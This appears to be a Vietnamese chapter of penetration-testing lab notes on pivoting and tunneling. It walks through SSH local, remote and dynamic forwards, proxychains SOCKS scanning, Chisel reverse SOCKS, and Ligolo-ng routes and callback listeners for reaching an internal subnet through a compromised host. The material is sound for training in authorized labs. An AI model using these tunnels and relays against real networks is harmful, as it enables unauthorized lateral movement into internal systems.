# 07 · Pivot & tunneling — đúng điểm nghe và đúng chiều

[Mục lục](../README.md) · [Recon qua tunnel](01-recon.md) · [AD](08-active-directory.md)

## Tra cứu nhanh

- [1. Chọn cách kết nối](#1-chọn-cách-kết-nối)
- [2. SSH local, remote và dynamic](#2-ssh-local-remote-và-dynamic)
- [3. SOCKS: ứng dụng và DNS](#3-socks-ứng-dụng-và-dns)
- [4. Chisel reverse SOCKS và một service](#4-chisel-reverse-socks-và-một-service)
- [5. Ligolo-ng: interface → proxy → agent → session → route](#5-ligolo-ng-interface--proxy--agent--session--route)
- [6. Dịch vụ localhost của agent](#6-dịch-vụ-localhost-của-agent)
- [7. Callback và double pivot](#7-callback-và-double-pivot)
- [8. Chẩn đoán và hoàn nguyên](#8-chẩn-đoán-và-hoàn-nguyên)

```text
Kali (192.0.2.20) → Pivot (192.0.2.10 / 10.10.20.10) → Internal target (10.10.20.15)
                           └─ localhost:5432
```

IP/subnet dưới đây là ví dụ, phải thay bằng topology được cấp. Ghi rõ máy chạy lệnh, địa chỉ bind, exit point, protocol và chiều callback trước khi mở tunnel.

## 1. Chọn cách kết nối

| Nhu cầu | Chọn | Kiểm tra |
| --- | --- | --- |
| Một service nội bộ | SSH -L / Chisel reverse port | Endpoint nhìn từ Pivot |
| Nhiều kết nối TCP | SOCKS5 | Client/proxychains hỗ trợ TCP connect và DNS phù hợp |
| Subnet qua TUN | Ligolo-ng | Route, interface và agent đúng |
| Máy phía trong callback về Kali | Reverse listener/forward | Đường vào và đường ra là hai vấn đề riêng |
| Hai Pivot | Ghép từng đoạn đã thử riêng | Không route trùng/mất đường về proxy |

## 2. SSH local, remote và dynamic

Chạy trên Kali với tài khoản SSH hợp lệ ở Pivot:

```bash
PIVOT='192.0.2.10'
LAB_USER='student'

# Kali:15432 → Pivot-localhost:5432
ssh -N -L 127.0.0.1:15432:127.0.0.1:5432 "$LAB_USER@$PIVOT"

# Kali:1080 SOCKS; TCP đi ra từ Pivot
ssh -N -D 127.0.0.1:1080 "$LAB_USER@$PIVOT"
```

Remote forward chạy từ Pivot có thể SSH về Kali:

```bash
# Pivot → Kali SSH; Kali:15432 → service localhost của Pivot
ssh -N -R 127.0.0.1:15432:127.0.0.1:5432 student@192.0.2.20
```

Với `-L`, endpoint được kết nối từ phía SSH server; với `-R` có destination, endpoint được kết nối từ phía SSH client. Remote listener còn bị giới hạn bởi policy SSH/GatewayPorts. `-R 1080` không có destination là dynamic remote forwarding trên bản OpenSSH hỗ trợ; đừng trộn nó với cú pháp remote port cụ thể. [OpenSSH](https://man.openbsd.org/ssh)

## 3. SOCKS: ứng dụng và DNS

Ví dụ dòng cấu hình trong một file proxychains riêng:

```text
[ProxyList]
socks5 127.0.0.1 1080
```

```bash
proxychains4 -f ./lab-proxychains.conf \
  nmap -sT -Pn -n -p 445,5985 10.10.20.15
curl --socks5-hostname 127.0.0.1:1080 http://internal.lab.example/
```

Đọc các tùy chọn DNS của proxychains; `-n` ở Nmap tránh lookup nhưng không sửa ứng dụng dùng FQDN/Kerberos. Không dùng raw SYN/ICMP scan qua một TCP SOCKS rồi diễn giải mọi port filtered là trạng thái mạng thật.

## 4. Chisel reverse SOCKS và một service

Kali:

```bash
chisel server --port 9001 --reverse
```

Trên Pivot, dùng fingerprint server thực:

```bash
KALI_IP='192.0.2.20'
FINGERPRINT='REPLACE_WITH_SERVER_FINGERPRINT'
chisel client --fingerprint "$FINGERPRINT" "$KALI_IP:9001" R:socks
```

SOCKS listener nằm trên Kali/server; kết nối thoát từ Pivot/client. Muốn một service thay vì SOCKS:

```bash
chisel client --fingerprint "$FINGERPRINT" "$KALI_IP:9001" \
  R:127.0.0.1:15432:127.0.0.1:5432
```

Nếu server cần auth, cấu hình authfile hoặc auth theo help và giữ credential ngoài repo. Bind local listener vào loopback khi chỉ dùng trên Kali. Không nhầm IP của Pivot với địa chỉ bind listener ở phía Kali. [Chisel](https://github.com/jpillora/chisel)

## 5. Ligolo-ng: interface → proxy → agent → session → route

Kali:

```bash
sudo ip tuntap add user "$(whoami)" mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert
```

Trong console proxy:

```text
certificate_fingerprint
```

Pivot:

```bash
KALI_IP='192.0.2.20'
FINGERPRINT='REPLACE_WITH_PROXY_CERT_FINGERPRINT'
./agent -connect "$KALI_IP:11601" -accept-fingerprint "$FINGERPRINT"
```

Trong console proxy:

```text
session
tunnel_start --tun ligolo
```

Kali, với đúng subnet phía trong:

```bash
sudo ip route add 10.10.20.0/24 dev ligolo
ip route get 10.10.20.15
nmap -sT -Pn -n --unprivileged -p 445,5985 10.10.20.15
```

Tài liệu hiện tại dùng `tunnel_start`; ghi chú lớp có `start` ở bản cũ. Kiểm tra help, không ghép command giữa phiên bản. Có thể dùng `interface_create` thay tạo TUN thủ công khi bản đang dùng hỗ trợ. [Quickstart](https://docs.ligolo.ng/Quickstart/)

## 6. Dịch vụ localhost của agent

```bash
sudo ip route add 240.0.0.1/32 dev ligolo
nmap -sT -Pn -n --unprivileged -p 5432 240.0.0.1
```

`127.0.0.1` trên Kali vẫn là Kali. Mapping `240.0.0.1` qua interface mới tới localhost của agent đang chọn; không coi đây là địa chỉ thật của target. [Local ports](https://docs.ligolo.ng/Localhost/)

## 7. Callback và double pivot

Nếu Internal target chỉ nhìn được Pivot, tạo listener trên **agent Pivot** để chuyển về listener Kali. Trong console đúng session:

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
listener_list
```

Target callback tới IP Pivot:4444; proxy chuyển tới Kali-localhost:4444. Chỉ bind 0.0.0.0 khi bài lab cần và phạm vi mạng phù hợp. `--addr` thuộc agent, `--to` là endpoint phía proxy. [Listeners](https://docs.ligolo.ng/Listeners/)

Double pivot: mở một listener ở Pivot1 cho kết nối agent Pivot2 về proxy, tạo/chọn interface và session riêng, thêm đúng subnet của Pivot2 rồi kiểm tra từng hop. Không copy cả loạt route/listener của lab cũ nếu topology khác.

## 8. Chẩn đoán và hoàn nguyên

1. Pivot có kết nối được internal port không? Dùng client hoặc Test-NetConnection.
2. Agent/proxy còn kết nối? Đúng certificate/transport/port?
3. Đúng session và interface? `ip route get TARGET` đi đâu?
4. IP routing, DNS và auth/service name có nhất quán?
5. TCP/SOCKS/TUN đang hỗ trợ loại scan đang dùng?
6. Callback có đường về listener không?
7. Có xung đột subnet với VPN/route khác không?

Dọn đúng route/listener/interface do mình tạo; không xóa `tun0` của VPN. Ví dụ chỉ sau khi kết thúc lab:

```bash
sudo ip route del 10.10.20.0/24 dev ligolo
sudo ip route del 240.0.0.1/32 dev ligolo
sudo ip link del ligolo
```

Nguồn lớp: [Module 8](https://app.notion.com/p/86a2c47221b4410a9203581db348d822), [Flow · ToolBox](https://app.notion.com/p/3aefc7553bcc80b2b828d6b5d6edfd1b), [Resource · Tunneling](https://app.notion.com/p/38ffc7553bcc801f8c3cd93231135ebc).

[← 06 · Windows PE](06-windows-privesc.md) · [08 · AD →](08-active-directory.md)
